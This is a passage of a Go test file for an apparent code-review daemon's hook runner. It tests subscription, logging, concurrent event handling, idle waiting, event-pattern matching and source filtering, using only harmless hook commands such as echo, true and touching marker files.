	require.NoFileExists(t, markerFile, "repo hook fired for a different repo's event")
}

func TestHookRunnerStopUnsubscribes(t *testing.T) {
	t.Parallel()
	synctest.Test(t, func(t *testing.T) {
		broadcaster := events.NewBroadcaster()
		cfg := &config.Config{}

		before := broadcaster.SubscriberCount()
		hr := NewHookRunner(daemontest.NewStaticConfig(cfg), broadcaster, log.Default())
		afterSub := broadcaster.SubscriberCount()
		assert.Equal(t, before+1, afterSub, "subscriber count after NewHookRunner")

		hr.Stop()
		require.ErrorIs(t, hr.shellCtx.Err(), context.Canceled)
		synctest.Wait()

		afterStop := broadcaster.SubscriberCount()
		assert.Equal(t, before, afterStop, "subscriber count after Stop")
	})
}

// writeRepoConfig writes a .roborev.toml file into repoDir, failing the test on error.
func writeRepoConfig(t *testing.T, repoDir, content string) {
	t.Helper()
	require.NoError(t, os.WriteFile(filepath.Join(repoDir, ".roborev.toml"), []byte(content), 0o644))
}

func TestHandleEventLogsWhenHooksFired(t *testing.T) {
	var buf bytes.Buffer
	logger := log.New(&buf, "", 0)

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{Event: "review.completed", Command: noopCmd()},
			{Event: "review.completed", Command: noopCmd()},
		},
	}

	hr := NewHookRunner(daemontest.NewStaticConfig(cfg), events.NewBroadcaster(), logger)
	t.Cleanup(hr.Shutdown)
	hr.handleEvent(daemonapi.Event{
		Type:    "review.completed",
		JobID:   42,
		Repo:    t.TempDir(),
		SHA:     "abc",
		Verdict: "P",
	})

	hr.wg.Wait() // Wait for async goroutines

	logOutput := buf.String()
	assert.Contains(t, logOutput, "fired 2 hook(s)")
	assert.Contains(t, logOutput, "review.completed")
	assert.Contains(t, logOutput, "job 42")
}

func TestHandleEventNoLogWhenNoHooksMatch(t *testing.T) {
	var buf bytes.Buffer
	logger := log.New(&buf, "", 0)

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			{Event: "review.completed", Command: "echo test"},
		},
	}

	hr := &HookRunner{CfgGetter: daemontest.NewStaticConfig(cfg), Logger: logger}
	hr.handleEvent(daemonapi.Event{
		Type:  "review.failed",
		JobID: 99,
		Repo:  t.TempDir(),
		SHA:   "abc",
	})

	assert.NotContains(t, buf.String(), "fired")
}

func TestWaitUntilIdle_ConcurrentEvents(t *testing.T) {
	// A dedicated stress test proving WaitUntilIdle waits past the event-processing boundary
	// under timing races and concurrent broadcasts.
	if runtime.GOOS != "windows" {
		t.Parallel()
	}

	iterations := 50
	numEvents := 10
	if runtime.GOOS == "windows" {
		// Each hook starts a PowerShell process on Windows. Keep the test broad
		// enough to exercise concurrent broadcasts without exhausting CI time.
		iterations = 5
		numEvents = 4
	}

	tmpDir := t.TempDir()

	cfg := &config.Config{
		Hooks: []config.HookConfig{
			// We use a command that touches a file to verify execution.
			// It incorporates {job_id} to ensure we can verify each individual event fired.
			{Event: "review.completed", Command: daemontest.TouchCmd(filepath.Join(tmpDir, "job-{job_id}"))},
		},
	}

	for i := range iterations {
		hr, broadcaster := setupRunner(t, cfg)

		var wg sync.WaitGroup

		for j := range numEvents {
			wg.Add(1)
			go func(jobID int64) {
				defer wg.Done()
				broadcaster.Broadcast(daemonapi.Event{
					Type:     "review.completed",
					TS:       time.Now(),
					JobID:    jobID,
					Repo:     tmpDir,
					RepoName: "test",
					SHA:      "abc",
					Agent:    "test",
				})
			}(int64(i*100 + j))
		}

		// Wait for all broadcasts to be enqueued
		wg.Wait()

		// WaitUntilIdle must wait until all hooks for queued events have finished
		hr.WaitUntilIdle()

		// Verify all hook marker files were created
		for j := range numEvents {
			markerFile := filepath.Join(tmpDir, fmt.Sprintf("job-%d", i*100+j))
			_, err := os.Stat(markerFile)
			require.NoError(t, err)
		}
	}
}

func TestWaitUntilIdle_StopDoesNotDeadlock(t *testing.T) {
	synctest.Test(t, func(t *testing.T) {
		cfg := &config.Config{
			Hooks: []config.HookConfig{
				{Event: "review.completed", Command: "true"},
			},
		}
		b := events.NewBroadcaster()
		hr := NewHookRunner(daemontest.NewStaticConfig(cfg), b, log.Default())

		done := make(chan struct{})
		go func() {
			hr.WaitUntilIdle()
			close(done)
		}()

		// Let WaitUntilIdle reach the listener before stopping it.
		synctest.Wait()
		hr.Stop()
		<-done
	})
}

func TestHookEventFires(t *testing.T) {
	assert := assert.New(t)
	assert.True(HookEventFires("goal_review.completed", ""))
	assert.False(HookEventFires("goal_review.*", "beads"))
	assert.True(HookEventFires("review.failed", ""))
	assert.True(HookEventFires("review.*", ""))
	assert.False(HookEventFires("review.done", ""))
	assert.False(HookEventFires("job.*", ""))
}

func TestHookRunnerSourceFilter(t *testing.T) {
	tmpDir := t.TempDir()
	markerFile := filepath.Join(tmpDir, "source-hook-fired")
	cfg := &config.Config{
		Hooks: []config.HookConfig{{
			Event:   "review.completed",
			Sources: []string{storage.JobSourceCIBranch},
			Command: daemontest.TouchCmd(markerFile),
		}},
	}
	hr, broadcaster := setupRunner(t, cfg)
	event := func(jobID int64, source string) daemonapi.Event {
		return daemonapi.Event{
			Type: "review.completed", TS: time.Now(), JobID: jobID, Repo: tmpDir,
			RepoName: "test", SHA: "abc", Branch: "main", Source: source, Verdict: "F",
		}
	}

	broadcaster.Broadcast(event(1, storage.JobSourceCI))
	broadcaster.Broadcast(event(2, ""))
	hr.WaitUntilIdle()
	assert.NoFileExists(t, markerFile, "pull request and explicit reviews do not match a ci_branch hook")

	broadcaster.Broadcast(event(3, storage.JobSourceCIBranch))
	hr.WaitUntilIdle()
	assert.FileExists(t, markerFile)
}
